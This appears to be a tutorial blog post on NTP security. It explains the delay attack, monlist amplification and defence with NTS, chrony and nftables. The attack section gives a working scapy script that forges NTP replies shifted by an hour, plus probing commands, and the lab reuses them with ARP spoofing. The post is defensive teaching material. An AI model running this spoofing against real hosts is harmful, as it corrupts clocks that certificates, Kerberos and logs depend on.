---
title: "NTP and security: time spoofing, amplification and Network Time Security"
description: "Time is a security dependency: certificates, Kerberos, logs and TOTP stop working if the clock is wrong. How NTP works, how it gets attacked (delay attack, monlist) and how to protect it with NTS, chrony and nftables."
slug: "ntp-security-nts"
date: 2026-10-21T09:00:00+02:00
lastmod: 2026-10-21T09:00:00+02:00
categories:
    - Security
    - Networking
tags:
    - Network Security
    - Attacks
    - Hardening
    - Linux
    - Firewall
keywords:
    - NTP
    - NTS
    - chrony
    - time spoofing
    - NTP amplification
    - monlist
image: "cover-en.jpg"
toc: true
math: true
links:
  - title: "RFC 5905 — Network Time Protocol Version 4"
    description: "The NTPv4 specification, with timestamps, selection algorithms and operating modes."
    website: https://www.rfc-editor.org/rfc/rfc5905
  - title: "RFC 8915 — Network Time Security for the Network Time Protocol"
    description: "NTS: NTP-KE handshake over TLS and authentication of NTP packets with cookies and AEAD."
    website: https://www.rfc-editor.org/rfc/rfc8915
  - title: "RFC 8633 — Network Time Protocol Best Current Practices"
    description: "Operational recommendations for configuring and protecting NTP servers and clients."
    website: https://www.rfc-editor.org/rfc/rfc8633
  - title: "chrony — documentazione ufficiale"
    description: "chrony.conf reference, including the nts, minsources and makestep options."
    website: https://chrony-project.org/documentation.html
---

## Why it matters

Nobody puts the clock in the threat model, yet a lot of security depends on it. The validity of
[TLS]({{< relref "post/tls-deep-dive" >}}) certificates is a range of dates; Kerberos rejects tickets if the skew
exceeds typically 5 minutes; TOTP codes are functions of time; log correlation in the
[SIEM]({{< relref "post/siem-log-correlation" >}}) is useless if every host has a different time; DNSSEC has validity
windows for signatures. Whoever controls a host's clock can revive expired or revoked certificates,
expire tickets and move the traces of an attack outside the analysis window.

NTP, born in 1985, by default uses UDP/123 in cleartext and without authentication: a convenient target.

## How it works

The client sends a request with its own timestamp, the server replies adding its own.
With the four timestamps $t_0$ (client send), $t_1$ (server receive), $t_2$ (server send) and $t_3$
(client receive) you compute offset and delay:

$$\theta = \frac{(t_1 - t_0) + (t_2 - t_3)}{2} \qquad \delta = (t_3 - t_0) - (t_2 - t_1)$$

The formula assumes symmetric paths: if the outbound leg takes $d_a$ and the return $d_r$, the error on $\theta$ is
$(d_a - d_r)/2$. That is the lever of the delay attack.

```mermaid
sequenceDiagram
    participant C as Client
    participant M as On-path attacker
    participant S as NTP server
    C->>M: Request (t0)
    Note over M: holds the packet for +800 ms
    M->>S: Request (t0)
    S-->>M: Response (t1, t2)
    M-->>C: Response (t3 = t0 + δ + 800 ms)
    Note over C: θ wrong by about 400 ms
```

NTP is not authenticated by default: the Source Address and timestamps aren't verified. There is symmetric
authentication with a MAC (shared keys), rarely used because it requires distributing secrets.

## The attack

Two classic scenarios.

**1. Amplification (DDoS reflection).** Until 2013 `ntpd` answered the `monlist` control command
(CVE-2013-5211) with the list of the last 600 clients: a small request, a huge response, a spoofable
source address. The factor is $A = \frac{B_{\text{risposta}}}{B_{\text{richiesta}}}$ and with `monlist` it exceeded several hundred
(the topic is covered in [anatomy of DDoS]({{< relref "post/ddos-anatomy-and-mitigation" >}})). On exposed servers you
can still check today whether the service answers control queries:

```bash
# does the server answer control queries (mode 6/7)? If so, it is a potential amplifier
ntpq -c rv 203.0.113.10
nmap -sU -p 123 --script ntp-info 203.0.113.10
```

**2. Time spoofing and delay attack.** With an on-path position (ARP spoofing, see
[layer 2]({{< relref "post/layer2-attacks-arp-spoofing" >}})) you just need to modify or delay packets. Without
authentication the client also accepts forged responses. An example with `scapy` that replies with a time shifted by one hour:

```python
from scapy.all import *
from scapy.layers.ntp import NTP

def spoof(pkt):
    if pkt.haslayer(NTP) and pkt[UDP].dport == 123:
        resp = IP(src=pkt[IP].dst, dst=pkt[IP].src) / UDP(sport=123, dport=pkt[UDP].sport) \
               / NTP(mode=4, stratum=2, recv=pkt[NTP].sent + 3600, sent=pkt[NTP].sent + 3600)
        send(resp, verbose=0)

sniff(filter="udp port 123", prn=spoof)
```

Modern clients resist huge jumps (chrony with a limited `makestep` corrects them only gradually and can refuse them with `maxchange`, ntpd stops beyond its 1000 s panic threshold),
but small, gradual shifts get through, and a freshly booted host accepts almost anything.

## The defence

**NTS** (RFC 8915) adds two phases. In *NTP-KE* (TCP/4460, TLS 1.3) client and server authenticate the server
with its certificate and derive AEAD keys, plus a set of opaque *cookies*. Then the normal NTP packets (UDP/123) carry
a *unique identifier*, a cookie (never reused: no tracking) and an AEAD authenticator. An on-path attacker cannot
forge responses or modify timestamps; they can still delay them, but authentication makes the rest detectable.
Delay is contained with several independent sources. Client configuration with `chrony`:

```ini {hl_lines=[2,3,5,6]}
# /etc/chrony/chrony.conf
server time.cloudflare.com iburst nts
server nts.netnod.se iburst nts
pool 2.debian.pool.ntp.org iburst
minsources 3
makestep 1.0 3
ntsdumpdir /var/lib/chrony
cmdport 0
```

The highlighted lines: two servers authenticated with `nts`, `minsources 3` which requires a quorum before
synchronising, `makestep 1.0 3` which allows jumps only in the first 3 updates, and `cmdport 0` which disables
the remote control interface. Check with `chronyc -N authdata` (`Mode` column = NTS) and `chronyc sources -v`.

On the network side, the internal NTP server is the only one that talks to the outside; other hosts use it as their only source:

```nft
table inet filter {
    chain forward {
        type filter hook forward priority 0; policy drop;
        ip saddr 10.0.0.0/24 ip daddr 10.0.10.5 udp dport 123 accept
        ip saddr 10.0.10.5 tcp dport 4460 accept
        ip saddr 10.0.10.5 udp dport 123 accept
        ct state established,related accept
    }
}
```

If you run a classic `ntpd`, apply `restrict default kod nomodify notrap nopeer noquery`; version ≥ 4.2.7p26 closes `monlist`.
Monitoring completes the picture: `chronyc tracking` exposes the offset (a sudden jump is an indicator to send to the SIEM).

## Lab

With three containers (client, `chrony` server, attacker) on the same bridge:

1. On the server run `chronyd` with `allow 10.0.0.0/24`; on the client synchronise in cleartext and watch `chronyc tracking`.
2. From the attacker, do ARP spoofing and use the scapy script above: how far does the client move? Why not a whole hour?
3. Switch the client to NTS (server with `ntsservercert`/`ntsserverkey`): what changes in the capture with `tcpdump -n port 123 or port 4460`?

{{< rawhtml >}}
<details><summary>Solution</summary>
<ol>
<li>With cleartext NTP, <code>chronyc tracking</code> shows the server's <code>Reference ID</code> and an offset of a few milliseconds.</li>
<li>The client does not jump by 3600 s. chrony discards the source as a <em>falseticker</em> if it disagrees with the majority, and does not synchronise if there are fewer valid sources than <code>minsources</code>. After the first updates, <code>makestep</code> no longer allows jumps: an accepted error is corrected only gradually, and refusing it takes <code>maxchange</code>. To move it you have to proceed in small gradual steps, or act on a freshly booted host.</li>
<li>A TLS handshake appears on TCP/4460, then longer UDP/123 packets (extension fields with cookie and authenticator). Forged responses have no valid authenticator and are discarded: <code>chronyc -N authdata</code> shows the cookie counters and the NTS mode.</li>
</ol>
</details>
{{< /rawhtml >}}

## Conclusion

Time is a silent dependency of almost every security control. Cleartext NTP can be spoofed and abused as an
amplifier; the defence is pragmatic: NTS where possible, at least three independent sources, limited jumps, control
commands closed, a single exit to the Internet and monitoring of the offset.

**Next in the series:** [Back to the roadmap]({{< relref "post/network-security-roadmap" >}})
